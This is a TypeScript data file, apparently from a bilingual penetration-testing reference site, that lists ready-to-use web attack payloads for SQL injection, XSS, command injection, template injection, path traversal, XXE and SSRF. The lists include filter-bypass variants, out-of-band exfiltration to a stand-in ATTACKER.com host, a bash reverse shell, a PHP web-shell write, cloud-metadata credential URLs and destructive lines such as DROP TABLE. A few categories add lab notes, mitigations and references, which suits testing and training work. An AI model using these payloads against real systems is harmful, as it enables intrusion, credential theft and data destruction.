import type { LocalizedString } from "@/lib/i18n/types"
import { aiSecurityCategories } from "./ai-security-payloads"
import { modernWebCategories } from "./modern-web-payloads"
import { apiSecurityCategories } from "./api-security-payloads"

export interface PayloadReference {
  label: string
  url: string
}

export interface PayloadCategory {
  /** Stable slug for permanent favorite keys. Optional; derived from title if absent. */
  id?: string
  title: LocalizedString
  description: LocalizedString
  tag: string
  tagColor: string
  payloads: string[]
  /** Technologies this category relates to, for the technology filter. */
  tech?: string[]
  /** ISO date the category was added (drives the NEW badge, with TTL). */
  added?: string
  /** ISO date the category was last updated (drives the UPDATED badge, with TTL). */
  updated?: string
  /** Reproducible, isolated lab walkthrough using fictitious data / your own authorized environment. */
  lab?: LocalizedString
  /** Defensive guidance: how to prevent or remediate this class of issue. */
  mitigation?: LocalizedString
  /** Official / authoritative references (OWASP, W3C, FIDO, specs, NVD/CISA). */
  references?: PayloadReference[]
}

export const sqliClassic: PayloadCategory = {
  title: "SQLi — Classic",
  description: "Payloads básicos de inyección SQL para tests iniciales en parámetros GET/POST",
  tag: "SQL Injection",
  tagColor: "bg-pink-500/10 text-pink-400 border-pink-500/20",
  payloads: [
    `'`,
    `''`,
    `'--`,
    `'--+`,
    `' OR '1'='1`,
    `' OR '1'='1'--`,
    `' OR '1'='1'/*`,
    `' OR 1=1--`,
    `' OR 1=1#`,
    `' OR 1=1/*`,
    `') OR ('1'='1`,
    `') OR ('1'='1'--`,
    `' OR 'x'='x`,
    `" OR "1"="1`,
    `" OR "1"="1"--`,
    `" OR 1=1--`,
    `1' ORDER BY 1--`,
    `1' ORDER BY 2--`,
    `1' ORDER BY 3--`,
    `1' GROUP BY 1,2,--`,
    `1' UNION SELECT NULL--`,
    `1' UNION SELECT NULL,NULL--`,
    `1' UNION SELECT NULL,NULL,NULL--`,
    `' HAVING 1=1--`,
    `' HAVING '1'='1`,
    `1; DROP TABLE users--`,
    `1; SELECT SLEEP(5)--`,
    `admin'--`,
    `admin' #`,
    `' OR 1=1 LIMIT 1--`,
  ],
}

export const sqliUnionBased: PayloadCategory = {
  title: "SQLi — UNION Based",
  description: "Extracción de datos mediante UNION SELECT para enumerar bases de datos, tablas y columnas",
  tag: "SQL Injection",
  tagColor: "bg-pink-500/10 text-pink-400 border-pink-500/20",
  payloads: [
    `' UNION SELECT NULL--`,
    `' UNION SELECT NULL,NULL--`,
    `' UNION SELECT NULL,NULL,NULL--`,
    `' UNION SELECT 1--`,
    `' UNION SELECT 1,2--`,
    `' UNION SELECT 1,2,3--`,
    `' UNION SELECT username,password FROM users--`,
    `' UNION SELECT table_name,NULL FROM information_schema.tables--`,
    `' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users'--`,
    `' UNION SELECT schema_name,NULL FROM information_schema.schemata--`,
    `' UNION SELECT @@version,NULL--`,
    `' UNION SELECT user(),NULL--`,
    `' UNION SELECT database(),NULL--`,
    `' UNION SELECT load_file('/etc/passwd'),NULL--`,
    `' UNION ALL SELECT NULL,NULL,NULL--`,
    `' UNION ALL SELECT 'a',NULL,NULL--`,
    `1 UNION SELECT NULL,NULL,NULL INTO OUTFILE '/var/www/html/shell.php'--`,
    `' UNION SELECT 1,group_concat(table_name),3 FROM information_schema.tables WHERE table_schema=database()--`,
    `' UNION SELECT 1,group_concat(column_name),3 FROM information_schema.columns WHERE table_name=0x7573657273--`,
    `' UNION SELECT 1,concat(username,0x3a,password),3 FROM users--`,
  ],
}

export const sqliErrorBased: PayloadCategory = {
  title: "SQLi — Error Based",
  description: "Extracción de datos a través de mensajes de error del motor de base de datos",
  tag: "SQL Injection",
  tagColor: "bg-pink-500/10 text-pink-400 border-pink-500/20",
  payloads: [
    `' AND EXTRACTVALUE(1,CONCAT(0x7e,database()))--`,
    `' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))--`,
    `' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT table_name FROM information_schema.tables LIMIT 0,1)))--`,
    `' AND UPDATEXML(1,CONCAT(0x7e,database()),1)--`,
    `' AND UPDATEXML(1,CONCAT(0x7e,(SELECT version())),1)--`,
    `' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(database(),0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--`,
    `' AND exp(~(SELECT * FROM(SELECT database())a))--`,
    `' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT((SELECT database()),0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--`,
    `1 AND GTID_SUBSET(CONCAT(0x7e,(SELECT database())),1)--`,
    `1 AND JSON_KEYS((SELECT CONVERT((SELECT CONCAT(0x7e,database())) USING utf8)))--`,
    `' OR 1 GROUP BY CONCAT(database(),FLOOR(RAND(0)*2)) HAVING MIN(0)--`,
    `' AND POLYGON((SELECT * FROM(SELECT * FROM(SELECT database())a)b))--`,
    `' AND ROW(1,1)>(SELECT COUNT(*),CONCAT(database(),0x3a,FLOOR(RAND()*2))x FROM (SELECT 1 UNION SELECT 2)a GROUP BY x LIMIT 1)--`,
  ],
}

export const sqliBlindBoolean: PayloadCategory = {
  title: "SQLi — Blind Boolean",
  description: "Inferencia de datos bit a bit cuando la app responde diferente ante condición true/false",
  tag: "SQL Injection",
  tagColor: "bg-pink-500/10 text-pink-400 border-pink-500/20",
  payloads: [
    `' AND 1=1--`,
    `' AND 1=2--`,
    `' AND SUBSTRING(database(),1,1)='a'--`,
    `' AND SUBSTRING(database(),1,1)='b'--`,
    `' AND (SELECT SUBSTRING(database(),1,1))='a'--`,
    `' AND ASCII(SUBSTRING(database(),1,1))>97--`,
    `' AND ASCII(SUBSTRING(database(),1,1))=109--`,
    `' AND (SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=database())>5--`,
    `' AND (SELECT LENGTH(database()))=5--`,
    `' AND (SELECT SUBSTRING(username,1,1) FROM users LIMIT 0,1)='a'--`,
    `' AND IF(1=1,SLEEP(0),0)--`,
    `' AND IF(1=2,SLEEP(0),1)--`,
    `1' AND (SELECT 1 FROM users WHERE username='admin' AND LENGTH(password)>5)--`,
    `1' AND (SELECT 1 FROM users WHERE username='admin' AND SUBSTRING(password,1,1)='a')--`,
  ],
}

export const sqliTimeBased: PayloadCategory = {
  title: "SQLi — Time Based Blind",
  description: "Detección y extracción inferencial mediante retardos de tiempo (SLEEP / WAITFOR / pg_sleep)",
  tag: "SQL Injection",
  tagColor: "bg-pink-500/10 text-pink-400 border-pink-500/20",
  payloads: [
    `'; WAITFOR DELAY '0:0:5'--`,
    `'; WAITFOR DELAY '0:0:5'--+`,
    `1; WAITFOR DELAY '0:0:5'--`,
    `' AND SLEEP(5)--`,
    `' AND SLEEP(5)#`,
    `' OR SLEEP(5)--`,
    `1' AND SLEEP(5)--`,
    `1 AND SLEEP(5)--`,
    `'; SELECT SLEEP(5)--`,
    `' AND (SELECT SLEEP(5))--`,
    `' AND IF(1=1,SLEEP(5),0)--`,
    `' AND IF(1=2,SLEEP(5),0)--`,
    `' AND IF((SELECT COUNT(*) FROM users)>0,SLEEP(5),0)--`,
    `' AND IF(SUBSTRING(database(),1,1)='a',SLEEP(5),0)--`,
    `'; SELECT pg_sleep(5)--`,
    `1; SELECT pg_sleep(5)--`,
    `' || pg_sleep(5)--`,
    `'; EXEC xp_cmdshell('ping 127.0.0.1 -n 5')--`,
    `' AND BENCHMARK(5000000,MD5(1))--`,
    `' OR BENCHMARK(5000000,MD5(1))--`,
  ],
}

export const sqliObfuscated: PayloadCategory = {
  title: "SQLi — Obfuscado / WAF Bypass",
  description: "Variantes con case mixing, comentarios inline, codificación hex, double-encode para evadir filtros",
  tag: "SQL Injection",
  tagColor: "bg-pink-500/10 text-pink-400 border-pink-500/20",
  payloads: [
    `' /*!UNION*/ /*!SELECT*/ NULL--`,
    `' /*!50000UNION*//*!50000SELECT*/ NULL,NULL--`,
    `'/**/UNION/**/SELECT/**/NULL--`,
    `'%09UNION%09SELECT%09NULL--`,
    `'%0aUNION%0aSELECT%0aNULL--`,
    `' uNiOn SeLeCt NULL--`,
    `' UnIoN ALL SeLeCt NULL,NULL--`,
    `'+UNION+SELECT+NULL--`,
    `'%2BUNION%2BSELECT%2BNULL--`,
    `0x27206f7220273127313d27`,
    `' OR 0x31=0x31--`,
    `' OR CHAR(49)=CHAR(49)--`,
    `' OR 0b1=0b1--`,
    `'' OR '1'='1`,
    `%27%20OR%20%271%27%3D%271`,
    `%2527 OR %25271%2527%253D%25271`,
    `' OR/**/'1'/**/=/**/'1`,
    `'||'1'='1`,
    `'\||'1'='1`,
    `' OR 2>1--`,
    `' OR 'unusual'='unusual`,
    `';EXEC(CHAR(115)+CHAR(101)+CHAR(108)+CHAR(101)+CHAR(99)+CHAR(116)+CHAR(32)+CHAR(49))--`,
    `'; DECLARE @q NVARCHAR(4000) SET @q='SEL'+'ECT 1' EXEC(@q)--`,
    `' AND 1=1 UNION%23foo*%0D%0Abar%0D%0ASELECT%23foo%0D%0A1,2,3--`,
    `' AND EXTRACTVALUE(0x0a,CONCAT(0x0a,(SELECT/**/database())))--`,
  ],
}

export const sqliOOB: PayloadCategory = {
  title: "SQLi — Out-of-Band (OOB)",
  description: "Exfiltración de datos mediante DNS o HTTP hacia un servidor externo (requiere outbound network)",
  tag: "SQL Injection",
  tagColor: "bg-pink-500/10 text-pink-400 border-pink-500/20",
  payloads: [
    `'; EXEC master..xp_dirtree '//ATTACKER.com/a'--`,
    `'; EXEC master..xp_fileexist '//ATTACKER.com/a'--`,
    `' UNION SELECT load_file(CONCAT('\\\\\\\\',(SELECT database()),'.ATTACKER.com\\\\a'))--`,
    `' AND LOAD_FILE(CONCAT(0x5c5c5c5c,(SELECT database()),0x2e4154544143.4b45522e636f6d5c5c61))--`,
    `' OR 1=1 INTO OUTFILE '\\\\\\\\ATTACKER.com\\\\share\\\\output.txt'--`,
    `'; EXEC xp_cmdshell 'nslookup ATTACKER.com'--`,
    `'; EXEC xp_cmdshell 'curl http://ATTACKER.com/?d=$(whoami)'--`,
    `' AND UTL_HTTP.REQUEST('http://ATTACKER.com/'||(SELECT user FROM dual)) IS NOT NULL--`,
    `' UNION SELECT UTL_HTTP.REQUEST('http://ATTACKER.com/'||user) FROM dual--`,
    `' AND (SELECT * FROM (SELECT(UTL_INADDR.get_host_addr(CONCAT((SELECT user FROM dual),'.ATTACKER.com'))))a)--`,
    `'; COPY (SELECT database()) TO PROGRAM 'curl http://ATTACKER.com/?d='||current_database()--`,
  ],
}

export const xssClassic: PayloadCategory = {
  title: "XSS — Classic",
  description: "Payloads básicos de Cross-Site Scripting con etiquetas <script> y atributos de evento",
  tag: "XSS",
  tagColor: "bg-yellow-500/10 text-yellow-400 border-yellow-500/20",
  payloads: [
    `<script>alert(1)</script>`,
    `<script>alert('XSS')</script>`,
    `<script>alert(document.cookie)</script>`,
    `<script>alert(document.domain)</script>`,
    `<script>confirm(1)</script>`,
    `<script>prompt(1)</script>`,
    `<script>console.log(1)</script>`,
    `<img src=x onerror=alert(1)>`,
    `<img src="x" onerror="alert(1)">`,
    `<img src=x onerror=alert(document.cookie)>`,
    `<svg onload=alert(1)>`,
    `<svg/onload=alert(1)>`,
    `<svg onload="alert(1)">`,
    `<body onload=alert(1)>`,
    `<input autofocus onfocus=alert(1)>`,
    `<select autofocus onfocus=alert(1)>`,
    `<textarea autofocus onfocus=alert(1)>`,
    `<video src=x onerror=alert(1)>`,
    `<audio src=x onerror=alert(1)>`,
    `<details open ontoggle=alert(1)>`,
    `<marquee onstart=alert(1)>`,
    `"><script>alert(1)</script>`,
    `'><script>alert(1)</script>`,
    `</title><script>alert(1)</script>`,
    `</textarea><script>alert(1)</script>`,
    `</script><script>alert(1)</script>`,
  ],
}

export const xssFilterBypass: PayloadCategory = {
  title: "XSS — Filter Bypass",
  description: "Técnicas para evadir filtros básicos: mayúsculas, null bytes, comentarios, atributos redundantes",
  tag: "XSS",
  tagColor: "bg-yellow-500/10 text-yellow-400 border-yellow-500/20",
  payloads: [
    `<ScRiPt>alert(1)</ScRiPt>`,
    `<SCRIPT>alert(1)</SCRIPT>`,
    `<sCrIpT>alert(1)</ScRiPt>`,
    `<img SRC=x oNErRoR=alert(1)>`,
    `<IMG SRC="x" ONERROR="alert(1)">`,
    `<scr<script>ipt>alert(1)</scr</script>ipt>`,
    `<scr\x00ipt>alert(1)</scr\x00ipt>`,
    `<scr\x09ipt>alert(1)</scrip>`,
    `<scr\x0aipt>alert(1)</scrip>`,
    `<scr\x0dipt>alert(1)</scrip>`,
    `<img src="x" onerror = "alert(1)">`,
    `<img src=x onerror\t=alert(1)>`,
    `<img src=x onerror\r=alert(1)>`,
    `<img src=x onerror\n=alert(1)>`,
    `<img src=x onerror/=alert(1)>`,
    `< img src=x onerror=alert(1)>`,
    `<img src=x onerror=alert\x28\x31\x29>`,
    `<img src=x onerror=alert&#x28;1&#x29;>`,
    `<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>`,
    `<a href="javascript:alert(1)">click</a>`,
    `<a href="javascript:alert(1)" >click</a>`,
    `<a href="jAvAsCrIpT:alert(1)">click</a>`,
    `<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;:alert(1)">click</a>`,
    `<a href="java&#9;script:alert(1)">click</a>`,
    `<a href="java&#10;script:alert(1)">click</a>`,
    `<a href="java&#13;script:alert(1)">click</a>`,
    `<!--<img src="--><img src=x onerror=alert(1)>`,
    `<comment><img src="</comment><img src=x onerror=alert(1)>`,
  ],
}

export const xssObfuscated: PayloadCategory = {
  title: "XSS — Obfuscado / Encodings",
  description: "Payloads usando HTML entities, Unicode escapes, URL encoding, JS string splitting y eval tricks",
  tag: "XSS",
  tagColor: "bg-yellow-500/10 text-yellow-400 border-yellow-500/20",
  payloads: [
    `&lt;script&gt;alert(1)&lt;/script&gt;`,
    `&#60;script&#62;alert(1)&#60;/script&#62;`,
    `&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;`,
    `<script>alert(1)</script>`,
    `%3Cscript%3Ealert%281%29%3C%2Fscript%3E`,
    `%253Cscript%253Ealert(1)%253C/script%253E`,
    `<img src=x onerror=eval(atob('YWxlcnQoMSk='))>`,
    `<img src=x onerror=eval(String.fromCharCode(97,108,101,114,116,40,49,41))>`,
    `<img src=x onerror=alert(1)>`,
    `<svg><script>alert&#40;1&#41;</script></svg>`,
    `<svg><script>alert(1&#41;</script></svg>`,
    `<svg><script>&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;</script></svg>`,
    `<math><a xlink:href="javascript:alert(1)">click</a></math>`,
    `<table background="javascript:alert(1)">`,
    `<object data="javascript:alert(1)">`,
    `<iframe src="javascript:alert(1)">`,
    `<iframe srcdoc="<script>alert(1)</script>">`,
    `<form action="javascript:alert(1)"><input type="submit"></form>`,
    `<isindex type=image src=1 onerror=alert(1)>`,
    `<base href="javascript://"/><a href="/_ onclick=eval(atob(this.id))" id="YWxlcnQoMSk=">click</a>`,
    `<script>window['al'+'ert'](1)</script>`,
    `<script>(alert)(1)</script>`,
    `<script>alert(1)</script>`,
    `<script>alert(1)</script>`,
    `<script>\\u0061lert(1)</script>`,
    `<script>setTimeout('alert(1)',0)</script>`,
    `<script>setInterval('alert(1)',99999)</script>`,
    `<script>Function('alert(1)')()</script>`,
    `<script>[].constructor.constructor('alert(1)')()</script>`,
    `<script>(()=>{})['constructor']('alert(1)')()</script>`,
  ],
}

export const xssDOM: PayloadCategory = {
  title: "XSS — DOM Based",
  description: "Vectores que manipulan el DOM directamente: location.hash, document.write, innerHTML sinks",
  tag: "XSS",
  tagColor: "bg-yellow-500/10 text-yellow-400 border-yellow-500/20",
  payloads: [
    `#<script>alert(1)</script>`,
    `#<img src=x onerror=alert(1)>`,
    `javascript:alert(1)`,
    `data:text/html,<script>alert(1)</script>`,
    `data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==`,
    `"><img src=x onerror=alert(1)>`,
    `'-alert(1)-'`,
    `\'-alert(1)//`,
    `</script><img src=x onerror=alert(1)>`,
    `\";alert(1)//`,
    `';alert(1)//`,
    "`${alert(1)}`",
    `</title><img src=x onerror=alert(1)>`,
    `</style><img src=x onerror=alert(1)>`,
    `--></script><img src=x onerror=alert(1)>`,
    `</textarea><img src=x onerror=alert(1)>`,
  ],
}

export const xssPolyglot: PayloadCategory = {
  title: "XSS — Polyglots",
  description: "Payloads que funcionan en múltiples contextos (HTML, atributos, JS, URLs) simultáneamente",
  tag: "XSS",
  tagColor: "bg-yellow-500/10 text-yellow-400 border-yellow-500/20",
  payloads: [
    `jaVasCript:/*-/*\`/*\\\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0D%0A//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//\\x3e`,
    `'">><marquee><img src=x onerror=confirm(1)></marquee>"></plaintext\\></|\\><plaintext/onmouseover=prompt(1)><script>prompt(1)</script>@gmail.com<isindex formaction=javascript:alert(/XSS/) type=submit>'-->"></script><script>alert(1)</script>`,
    `';alert(String.fromCharCode(88,83,83))//\\';alert(String.fromCharCode(88,83,83))//";alert(String.fromCharCode(88,83,83))//\\";alert(String.fromCharCode(88,83,83))//--></SCRIPT>">'><SCRIPT>alert(String.fromCharCode(88,83,83))</SCRIPT>`,
    `" onclick=alert(1)//<button ' onclick=alert(1)//> */ alert(1)//`,
    `'">><img src=xxx:x onerror=javascript:alert(1)>`,
    `\`-alert(1)-\``,
    `<img/src=\`%00\` onerror=this.onerror=alert,1>`,
    `<script\\x20type="text/javascript">javascript:alert(1);</script>`,
  ],
}

export const cmdInjection: PayloadCategory = {
  title: "Command Injection — Classic",
  description: "Inyección de comandos OS en parámetros que pasan input a funciones system/exec/shell_exec",
  tag: "RCE",
  tagColor: "bg-red-500/10 text-red-400 border-red-500/20",
  payloads: [
    `; id`,
    `; whoami`,
    `; cat /etc/passwd`,
    `; ls -la`,
    `; pwd`,
    `& id`,
    `& whoami`,
    `| id`,
    `| whoami`,
    `|| id`,
    `|| whoami`,
    `\`id\``,
    `$(id)`,
    `$(whoami)`,
    `; id #`,
    `; id //`,
    `; id /*`,
    `1; id`,
    `1 && id`,
    `1 | id`,
    `1 || id`,
    `; sleep 5`,
    `& sleep 5`,
    `| sleep 5`,
    `$(sleep 5)`,
    `\`sleep 5\``,
    `;ping -c 5 127.0.0.1`,
    `& ping -c 5 127.0.0.1`,
    `| ping -c 5 127.0.0.1`,
    `; curl http://ATTACKER.com/$(whoami)`,
    `; wget http://ATTACKER.com/?d=$(id)`,
    `; nslookup ATTACKER.com`,
    `; bash -i >& /dev/tcp/ATTACKER.com/4444 0>&1`,
  ],
}

export const cmdInjectionObfuscated: PayloadCategory = {
  title: "Command Injection — Obfuscado",
  description: "Variantes con IFS, globbing, string splitting, env vars y encoding para evadir WAF/filtros",
  tag: "RCE",
  tagColor: "bg-red-500/10 text-red-400 border-red-500/20",
  payloads: [
    `; i$@d`,
    `; wh$@oami`,
    `; w'h'o'a'm'i`,
    `; w"h"o"a"m"i`,
    `; /bin/i\d`,
    `; /bi''n/id`,
    `; /b\in/id`,
    `; $IFS&&id`,
    `; id$IFS`,
    `; {id}`,
    `; {cat,/etc/passwd}`,
    `; {curl,http://ATTACKER.com}`,
    `;\t id`,
    `;\rid`,
    `;\nid`,
    `; id%0a`,
    `%0a id`,
    `%0d%0a id`,
    `%0a%0d id`,
    "$(echo 'aWQ=' | base64 -d | bash)",
    "$(echo 'd2hvYW1p' | base64 -d | bash)",
    "; $(printf 'i\\144')",
    "; $(printf '\\x69\\x64')",
    '; eval "$(echo aWQ=|base64 -d)"',
    "; X=$'id'; $X",
    "; $'\\x69\\x64'",
    "; echo${IFS}id|bash",
    "|${IFS}id",
    `;$IFS$9id`,
    `1;$()id`,
    "; bash${IFS}-c${IFS}'id'",
    `; env x='() { :;}; id' bash -c id 2>/dev/null`,
  ],
}

export const sstiPayloads: PayloadCategory = {
  title: "SSTI — Template Injection",
  description: "Detección y explotación de Server-Side Template Injection en Jinja2, Twig, Freemarker, ERB y más",
  tag: "SSTI",
  tagColor: "bg-orange-500/10 text-orange-400 border-orange-500/20",
  payloads: [
    "{{7*7}}",
    "{{7*'7'}}",
    "${7*7}",
    "<%= 7*7 %>",
    "#{7*7}",
    "*{7*7}",
    "@(7*7)",
    "{{config}}",
    "{{config.items()}}",
    "{{self.__dict__}}",
    "{{''.__class__.__mro__[2].__subclasses__()}}",
    "{{''.__class__.__mro__[1].__subclasses__()}}",
    "{{[].__class__.__base__.__subclasses__()}}",
    "{{''.__class__.__bases__[0].__subclasses__()[40]('/etc/passwd').read()}}",
    "{{''.__class__.__mro__[2].__subclasses__()[40]('/etc/passwd').read()}}",
    "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
    "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
    '{% for x in ().__class__.__base__.__subclasses__() %}{% if "warning" in x.__name__ %}{{x()._module.__builtins__[\'__import__\'](\'os\').popen(\'id\').read()}}{%endif%}{% endfor %}',
    "{{ ''.__class__.__mro__[2].__subclasses__()[40]('/var/www/html/shell.php', 'w').write('<?php system($_GET[cmd]); ?>') }}",
    "${''.__class__.__mro__[2].__subclasses__()[40]('/etc/passwd').read()}",
    "<%= File.open('/etc/passwd').read %>",
    "<%= system('id') %>",
    "<%= `id` %>",
    "${T(java.lang.Runtime).getRuntime().exec('id')}",
    "${T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec(T(java.lang.String).valueOf(new char[]{105,100})).getInputStream())}",
    "{% import os %}{{ os.system('id') }}",
    '{{range.constructor("return global.process.mainModule.require(\'child_process\').execSync(\'id\').toString()")()}}',
    "{{this.constructor.constructor('return process.env')()}}",
    '{{this.constructor.constructor(\'return require("child_process").execSync("id").toString()\')()}}',
  ],
  lab: {
    en: "Reproduce in a lab app (Flask+Jinja2 or the PortSwigger SSTI labs) rendering user input inside the template. Start with '{{7*7}}' to detect the engine and escalate only in your own environment. Fictitious data.",
    es: "Reproduce en una app de laboratorio (Flask+Jinja2 o los labs SSTI de PortSwigger) renderizando entrada del usuario en la plantilla. Empieza por '{{7*7}}' para detectar el motor y escala solo en tu entorno. Datos ficticios.",
  },
  mitigation: {
    en: "Don't render user input as a template; use logic-less or sandboxed templates; pass data as context, never as the template source; apply a variable allow-list and escaping by default.",
    es: "No renderices entrada del usuario como plantilla; usa plantillas lógicas-sin-código o sandbox; pasa datos como contexto, nunca como fuente de la plantilla; aplica allow-list de variables y escapado por defecto.",
  },
  references: [
    { label: "PortSwigger — Server-side template injection", url: "https://portswigger.net/web-security/server-side-template-injection" },
  ],
}

export const pathTraversal: PayloadCategory = {
  title: "Path Traversal / LFI",
  description: "Lectura de archivos locales arbitrarios mediante traversal en parámetros file/path/page",
  tag: "LFI / Traversal",
  tagColor: "bg-teal-500/10 text-teal-400 border-teal-500/20",
  payloads: [
    `../etc/passwd`,
    `../../etc/passwd`,
    `../../../etc/passwd`,
    `../../../../etc/passwd`,
    `../../../../../etc/passwd`,
    `../../../../../../etc/passwd`,
    `../../../../../../../etc/passwd`,
    `../../../../../../../../etc/passwd`,
    `../etc/passwd%00`,
    `../../etc/passwd%00`,
    `../../../../../etc/passwd%00`,
    `..%2Fetc%2Fpasswd`,
    `..%2F..%2Fetc%2Fpasswd`,
    `..%2F..%2F..%2Fetc%2Fpasswd`,
    `..%252Fetc%252Fpasswd`,
    `..%252F..%252Fetc%252Fpasswd`,
    `..%c0%afetc%c0%afpasswd`,
    `..%c1%9cetc%c1%9cpasswd`,
    `....//etc/passwd`,
    `....//....//etc/passwd`,
    `....//..//etc/passwd`,
    `....\\\\etc\\\\passwd`,
    `/etc/passwd`,
    `/etc/shadow`,
    `/etc/hosts`,
    `/etc/hostname`,
    `/proc/self/environ`,
    `/proc/self/cmdline`,
    `/proc/self/fd/0`,
    `/proc/version`,
    `/var/log/apache2/access.log`,
    `/var/log/apache/access.log`,
    `/var/log/nginx/access.log`,
    `/var/log/auth.log`,
    `C:\\Windows\\win.ini`,
    `C:\\Windows\\System32\\drivers\\etc\\hosts`,
    `C:\\boot.ini`,
    `php://filter/read=convert.base64-encode/resource=/etc/passwd`,
    `php://filter/convert.base64-encode/resource=index.php`,
    `php://input`,
    `data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+`,
    `expect://id`,
    `file:///etc/passwd`,
    `zip://shell.jpg#shell.php`,
    `phar://shell.phar/shell.php`,
  ],
}

export const xxePayloads: PayloadCategory = {
  title: "XXE — XML External Entities",
  description: "Lectura de archivos y SSRF mediante entidades externas XML en parsers mal configurados",
  tag: "XXE",
  tagColor: "bg-blue-500/10 text-blue-400 border-blue-500/20",
  payloads: [
    `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>`,
    `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/shadow">]>
<root>&xxe;</root>`,
    `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>
<root>&xxe;</root>`,
    `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://ATTACKER.com/xxe">]>
<root>&xxe;</root>`,
    `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
<root>&xxe;</root>`,
    `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE data [<!ENTITY file SYSTEM "file:///etc/passwd">]>
<data>&file;</data>`,
    `<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://ATTACKER.com/xxe.dtd">
  %xxe;
]>
<root>&send;</root>`,
    `<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % data SYSTEM "file:///etc/passwd">
  <!ENTITY % param1 "<!ENTITY exfil SYSTEM 'http://ATTACKER.com/?d=%data;'>">
  %param1;
]>
<foo>&exfil;</foo>`,
    `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/read=convert.base64-encode/resource=index.php">]>
<root>&xxe;</root>`,
    `<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "expect://id">]>
<root>&xxe;</root>`,
    `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///proc/self/environ">]>
<root>&xxe;</root>`,
    `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "jar:http://ATTACKER.com/xxe.jar!/xxe.txt">]>
<root>&xxe;</root>`,
  ],
  lab: {
    en: "Set up a lab endpoint that parses user XML with DTD enabled. Test reading a local fictitious file and OOB exfiltration against a server you control on localhost. The PortSwigger XXE labs are an alternative.",
    es: "Monta un endpoint de laboratorio que parsee XML del usuario con DTD habilitado. Prueba la lectura de un fichero ficticio local y el OOB-exfil contra un servidor que tú controles en localhost. Labs XXE de PortSwigger como alternativa.",
  },
  mitigation: {
    en: "Disable DTD/external-entity resolution in the parser (FEATURE_SECURE_PROCESSING, disallow-doctype-decl); use less dangerous formats (JSON) where possible; update XML libraries; filter/allow-list egress to prevent OOB.",
    es: "Desactiva resolución de DTD/entidades externas en el parser (FEATURE_SECURE_PROCESSING, disallow-doctype-decl); usa formatos menos peligrosos (JSON) cuando sea posible; actualiza librerías XML; filtra/allow-list de egress para evitar OOB.",
  },
  references: [
    { label: "OWASP — XXE Prevention Cheat Sheet", url: "https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html" },
    { label: "PortSwigger — XXE injection", url: "https://portswigger.net/web-security/xxe" },
  ],
}

export const ssrfPayloads: PayloadCategory = {
  title: "SSRF — Server-Side Request Forgery",
  description: "Acceso a servicios internos y metadata cloud desde el servidor mediante parámetros URL controlables",
  tag: "SSRF",
  tagColor: "bg-indigo-500/10 text-indigo-400 border-indigo-500/20",
  payloads: [
    `http://localhost/`,
    `http://127.0.0.1/`,
    `http://0.0.0.0/`,
    `http://[::1]/`,
    `http://0/`,
    `http://0x7f000001/`,
    `http://2130706433/`,
    `http://127.1/`,
    `http://127.0.1/`,
    `http://localhost:22/`,
    `http://localhost:80/`,
    `http://localhost:443/`,
    `http://localhost:3306/`,
    `http://localhost:6379/`,
    `http://localhost:9200/`,
    `http://localhost:8080/`,
    `http://169.254.169.254/`,
    `http://169.254.169.254/latest/meta-data/`,
    `http://169.254.169.254/latest/meta-data/iam/security-credentials/`,
    `http://169.254.169.254/latest/user-data/`,
    `http://169.254.169.254/computeMetadata/v1/`,
    `http://metadata.google.internal/computeMetadata/v1/?recursive=true`,
    `http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token`,
    `http://169.254.169.254/metadata/instance?api-version=2021-01-01`,
    `http://100.100.100.200/latest/meta-data/`,
    `http://192.168.0.1/`,
    `http://10.0.0.1/`,
    `http://172.16.0.1/`,
    `dict://127.0.0.1:6379/info`,
    `gopher://127.0.0.1:6379/_FLUSHALL%0D%0A`,
    `gopher://127.0.0.1:3306/_%00%00%01%85%a6...`,
    `file:///etc/passwd`,
    `file:///c:/windows/win.ini`,
    `ldap://127.0.0.1/`,
    `sftp://127.0.0.1/`,
    `tftp://127.0.0.1:69/TEST`,
    `http://127.0.0.1\@ATTACKER.com/`,
    `http://ATTACKER.com\@127.0.0.1/`,
